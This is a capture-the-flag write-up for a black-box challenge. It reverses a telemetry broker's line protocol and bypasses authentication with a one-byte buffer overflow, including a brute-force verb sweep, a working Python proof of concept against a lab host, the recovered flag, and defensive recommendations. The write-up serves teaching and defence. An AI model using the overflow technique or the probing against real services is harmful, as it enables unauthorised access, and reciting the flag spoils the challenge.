# Berth Right — one-byte overflow of a session auth flag, black-box

| | |
|---|---|
| **Competition** | ADF CSA Cyber Skills Challenge 2026 (CSC) |
| **Mission** | The Grid Under Siege |
| **Category** | Binary Exploitation (BX) |
| **Difficulty** | Proficient · 210 pts |
| **Target** | `10.6.91.232:9042` — `BROKER/1.0` telemetry broker |
| **Flag** | `FLAG{b2d5163828f0ab58e8bdcc9a5b9e15bd}` |

**Print edition:** [`pdf/berth-right.pdf`](../pdf/berth-right.pdf)


## TL;DR

`berth-gateway-01` exposes a telemetry broker on TCP/9042 speaking a line protocol (`AUTH`, `ALLOC`,
`WRITE`, `GET`, `FREE`, `DEA`, `QUIT`) with no firmware, binary or source. `GET` — the only path to the
sealed provisioning secret — answers `DENIED` in every ordinary state. The session holds a 32-byte data
buffer immediately followed by its authorisation byte, and `WRITE` hex-decodes the client's payload
into that buffer with no bounds check. Writing a 33rd non-zero byte overwrites the auth flag, after
which `GET` returns the secret. Four commands, no authentication, no secret guessing.

## The brief

> Saltmarsh Berthworks builds the ruggedised gateway appliances that aggregate sensor telemetry from
> quayside cranes and mooring systems across the Havenmond terminal. Each unit ships with a
> factory-sealed provisioning secret that the vendor's fleet-management backend uses to recognise and
> enrol the device, a value never meant to leave the appliance. One such unit, berth-gateway-01, has
> sat at the edge of the terminal network longer than intended, exposing its telemetry broker on TCP
> 9042 to the wider yard. The unit is fielded and sealed, so you go in blind: no firmware image,
> binary, or source is available, and your only interface is the live broker, speaking a proprietary,
> undocumented line protocol. Map the service, understand how it manages session state across a
> connection, and recover the appliance's sealed provisioning secret.

**Flag format:** `FLAG{32hexcharacters}` · **Skills:** black-box protocol reversing, state-machine enumeration, auth bypass

## What we were looking at

| Item | Detail |
|---|---|
| Target | `10.6.91.232:9042` (TCP) |
| Service | `BROKER/1.0` — line-framed telemetry broker, one client at a time |
| Supplied artefacts | none — fully black-box, no firmware, binary or source |
| Credentials | none — the broker has no authentication command that matters |

With no artefact, the entire challenge is inference: the error vocabulary, the dispatch shape, and the
boundary of the buffer all had to be recovered from the wire by differential probing. Only one host
answers on the lab segment, and only one TCP port is open, so there was no second service or host to
pivot to — the whole solve lives inside a single line protocol and its per-connection session struct.

## Attack chain at a glance

```text
 [0] Line protocol   AUTH · ALLOC <n> · WRITE <hex> · GET · FREE · DEA · QUIT
      │  3-byte dispatch (26^3 sweep proves the whole verb set)
      ▼
 [1] AUTH                     creates the per-connection session (never validates its argument)
      ▼
 [2] ALLOC 33                 obtains the 32-byte buffer + its adjacent auth byte
      ▼
 [3] WRITE 33 × 01           hex-decodes 33 bytes into data[32] → the 33rd byte lands on `authed`
      ▼
 [4] GET                      truthiness test passes → sealed provisioning secret
      └─▶ FLAG{b2d5163828f0ab58e8bdcc9a5b9e15bd}
```

## Reconnaissance

1. Surface and banner.

```bash
$ nmap -Pn -n -p- --open --min-rate 2000 10.6.91.232
PORT     STATE SERVICE
9042/tcp open  unknown

$ nc 10.6.91.232 9042
BROKER/1.0 READY
```

**Read:** a line protocol with a fixed verb table — and an error oracle (`ERR UNKNOWN`) for anything it
doesn't recognise.

2. Prove the dispatcher matches only three characters. `AUTHENTICATE`, `AUTHN`, `AUTHZ`, `ALLOCATE`
and `GETX` all reach the same handlers as `AUTH`/`ALLOC`/`GET` — the parser compares three bytes. The
command space therefore collapses from "words" to 26³ prefixes.

3. Exhaustive enumeration. A 3-character alphabet sweep (`AAA`…`ZZZ`, 17,576 probes pipelined six lines
per connection) is a complete, definitive map. It returned exactly six prefixes plus `QUI` (which
closes the socket and must be handled separately):

| Prefix | Verb | Behaviour observed |
|---|---|---|
| `AUT` | `AUTH` | `OK`; creates the session; second call → `ERR ALREADY` |
| `ALL` | `ALLOC <n>` | `OK`; allocates the session buffer; second call → `ERR ALLOCATED` |
| `WRI` | `WRITE <hex>` | `OK`; hex-decodes into the buffer; bad hex → `ERR BADHEX`; no buffer → `ERR NOBUF` |
| `GET` | `GET` | `DENIED` in every ordinary state |
| `FRE` | `FREE` | `OK`; clears the buffer; no buffer → `ERR NOBUF` |
| `DEA` | `DEA` | `OK`; requires a session, else `ERR NOSESS` |
| `QUI` | `QUIT` | `BYE`, then FIN |

**Read:** there is no `HELP`, `INFO`, `LIST`, `READ`, `DUMP`, `PEEK`, `SET` or `STAT` verb, and no
second host to fall back on. The state is per-connection (a reconnect always starts clean; the broker
serialises clients, accepting one at a time).

## The investigation

### Hypothesis 1 — `AUTH` needs the right secret

`AUTH` accepts wrong secrets, empty strings, 250-byte strings and role words, all with `OK`, and never
validates or echoes its argument. Long `AUTH` arguments (up to 250 bytes) never change `GET`, which
ruled out a stack overflow in the credentials path.

### Hypothesis 2 — `DEA` is a use-after-free setup

`AUTH → DEA` looks like a deactivate-then-reuse pattern (DEA needs a session and leaves `AUTH`
answering `ERR ALREADY`). The control test `AUTH → ALLOC 33 → WRITE 33 → GET` returned the flag
*without* `DEA`, disproving it as a red herring.

### Hypothesis 3 — the boundary is between the buffer and the auth flag

`ALLOC <n>` was accepted for `0`, `-1`, `10^9` and `10^21`, and multi-kilobyte `WRITE`s into an 8-byte
allocation neither crashed the daemon nor changed `GET` — so `size` was decorative. Sweeping write
lengths against a fixed allocation answered the real question: 32 bytes is inert, 33 bytes changes
behaviour, and only a *non-zero* 33rd byte flips the outcome.

### Hypothesis 4 — the "sealed secret" is a payload, not a credential

The intended entry condition — knowing the factory-sealed provisioning secret — is never required,
because the flag that records "you knew it" lives in the same overwritable struct as the data you are
allowed to write. The secret was never the thing you had to *know*; it was the thing you *receive*,
guarded by a byte stored next to a buffer the protocol lets you write freely. That reframing — from
"find the right state" to "find the field the refusal reads" — is what converted a wall of `DENIED`
into a four-command solve.

## What didn't work

| Attempt | Result | What it ruled out |
|---|---|---|
| Guess `AUTH` secrets / GET keys (~350 candidates, source ports 1883/9042/9043/9093) | `GET` stayed `DENIED` | No credential value gates the read |
| `AUTH → DEA` then read | same flag as without `DEA` | `DEA` is a decoy for this flag, not a UAF setup |
| Multi-kilobyte `WRITE` into an 8-byte `ALLOC` | no crash, no flag | `size` is not enforced — not a heap smash |
| `ALLOC -1` / `10^21` | `OK` | the argument is not a bound at all |

The pattern: every "authenticate properly" theory died on the oracle, while every "`size` matters"
theory died on measurement. The only field that changed behaviour was a single byte past the 32-byte
array — a boolean gate, not a credential.

## The breakthrough

The decisive observation was that when a service refuses a read in *every* reachable state, you should
stop looking for the right state and ask which field the refusal reads. `GET`'s gate is a truthiness
test on a byte that lives immediately after the buffer the protocol lets you write freely. The
"sealed provisioning secret" was never the credential you had to know — it was the *payload* you
receive, guarded by a flag stored next to a buffer you control. The boundary sweep was the proof: 32
bytes inert, 33 bytes decisive, and only a non-zero byte matters — a boolean gate, not a credential.

## Exploitation

Minimal trigger:

```python
import socket
s = socket.create_connection(("10.6.91.232", 9042))
print(s.recv(64))                      # BROKER/1.0 READY
for c in ["AUTH", "ALLOC 33", "WRITE " + "01" * 33, "GET"]:
    s.sendall(c.encode() + b"\n")
    print(s.recv(256))
```

```text
$ python3 poc.py
S: BROKER/1.0 READY
C: AUTH
S: OK
C: ALLOC 33
S: OK
C: WRITE 0101010101...01              (33 bytes)
S: OK
C: GET
S: FLAG{b2d5163828f0ab58e8bdcc9a5b9e15bd}
```

Boundary measurements that pin the mechanism:

| Trial | Result |
|---|---|
| `AUTH → ALLOC 33 → WRITE` 32×`01` → `GET` | `DENIED` (flag byte not reached) |
| `AUTH → ALLOC 33 → WRITE` 33×`01` → `GET` | **flag** |
| `AUTH → ALLOC 33 → WRITE` 32×`00` then `01` → `GET` | **flag** (only byte 33 matters) |
| `AUTH → ALLOC 33 → WRITE` 33×`00` → `GET` | `DENIED` (zero is falsy) |
| `AUTH → ALLOC 8 → WRITE` 33×`01` → `GET` | **flag** (`size` not enforced) |

So the winning sequence is **AUTH** (create session) → **ALLOC** (obtain the buffer, any size) →
**WRITE** 33 bytes with a non-zero byte at offset 33 → **GET**.

## Capturing the flag

```text
FLAG{b2d5163828f0ab58e8bdcc9a5b9e15bd}
```

Validated by format (`FLAG{32hexcharacters}`, 32 lowercase hex digits) and by the boundary table above:
the 32-byte and zero-filled controls both return `DENIED`, so the flag appears only when the auth byte
is genuinely overwritten with a non-zero value.

## How we solved it — reasoning

- **Fingerprint first.** `BROKER/1.0 READY` plus `ERR UNKNOWN` meant a line protocol with a fixed verb
  table and an error oracle — which made exhaustive enumeration cheap and preferable to guessing.
- **Exploit the dispatcher's shape.** Once "three-byte compare" was proven, the search space collapsed
  from words to 26³ prefixes, and a 17,576-probe sweep could *prove* the command set instead of
  assuming it.
- **Read the error vocabulary as the state machine.** `ERR NOSESS`, `ERR ALREADY`, `ERR ALLOCATED`,
  `ERR NOBUF`, `ERR BADHEX` each expose one internal field — session exists, authed set, buffer
  pointer, and a hex decoder. That is a malloc-style API wrapped around a per-connection struct.
- **Confirm the state is per-connection, not global.** The broker serialises clients and a reconnect
  starts clean, so the brief's "session state across a connection" phrase meant *within* one connection.
- **Close the easy doors with measurement, not intuition.** `GET` stayed `DENIED` for every plausible
  authorisation story: `AUTH` first, `AUTH`+`DEA` (deactivated), buffers in every state, exact fills,
  frees, source ports 1883/9042/9043/9093, and ~350 candidate `GET` keys and `AUTH` roles. Long `AUTH`
  arguments (up to 250 bytes) never changed anything, which ruled out a stack overflow in the
  credentials path and pointed at the *buffer* path instead — the only asymmetry left.
- **The winning question was "what is `size` supposed to protect, and where is the boundary?"** Sweeping
  write lengths answered it: a boolean flag sits one byte past a 32-byte array, and `WRITE` can reach
  it.

## Traps and gotchas

- **`QUIT` breaks naive sweeps** — `QUI` closes the socket, so a pipelined batch returns fewer lines
  than commands; reconnect and advance on short batches.
- **The broker accepts one client at a time** — a background sweep silently stalls any interactive
  probe; don't run them in parallel.
- **Lines are capped at ~256 bytes**, and the tail of an overlong line is parsed as a *new* command
  (visible as `OK\nERR UNKNOWN\n` after a 200-byte `WRITE`).
- **`ALLOC`'s argument is not a bound** — `ALLOC abc` and `ALLOC -1` return `OK`; believing it
  restricted `WRITE` would have hidden the overflow.
- **Zero-filled overflow is inert** — the gate reads the byte for truthiness, so `00` at offset 33
  gives `DENIED`. This is the fastest way to confirm the offset before declaring success.

## Defending against this

- **Bounds-check `WRITE` against `sizeof(data)` and against the `ALLOC` size** — the overflow exists
  solely because the hex decoder never compares decoded length to either bound.
- **Do not store authorisation state adjacent to attacker-writable data.** Put the auth flag in a
  separate, non-contiguous structure so a buffer over-write cannot reach it.
- **Reject out-of-contract verbs loudly.** The 3-byte prefix dispatch silently accepts `AUTHN`,
  `AUTHZ`, `ALLOCATE` — enumerate a fixed command table and refuse anything not in it.
- **Gate `GET` on a real capability**, e.g. a server-issued session token or a per-device key, not a
  single mutable boolean.
- **Log and rate-limit anomalous `WRITE` sizes** relative to the `ALLOC` size — a 33-byte write into an
  8-byte allocation is a clear signal that would have flagged this exploit immediately.
- **Move the auth flag out of the writable struct.** A `uint8 authed` separated from `data[]` (or held
  in a different object) makes the one-byte overflow harmless even if `WRITE` is never bounds-checked.

## Appendix — state machine

```text
struct session {
    int   in_use;
    size_t size;        /* ALLOC <n>, never enforced on WRITE */
    char  data[32];     /* WRITE target */
    int   authed;       /* one byte past data[] */
};
```

## Tags

`protocol-reversing`, `black-box`, `session-state`, `buffer-overflow`, `auth-bypass`, `tcp`, `broker`

---

*Evidence provenance: this write-up reconstructs the engagement on the original CSC lab instance
(`10.6.91.232`), which expired at the end of the event; transcripts are the ones captured during the
solve. The challenge has since been re-published on the ADFCSA 2026 Write-Ups board.*
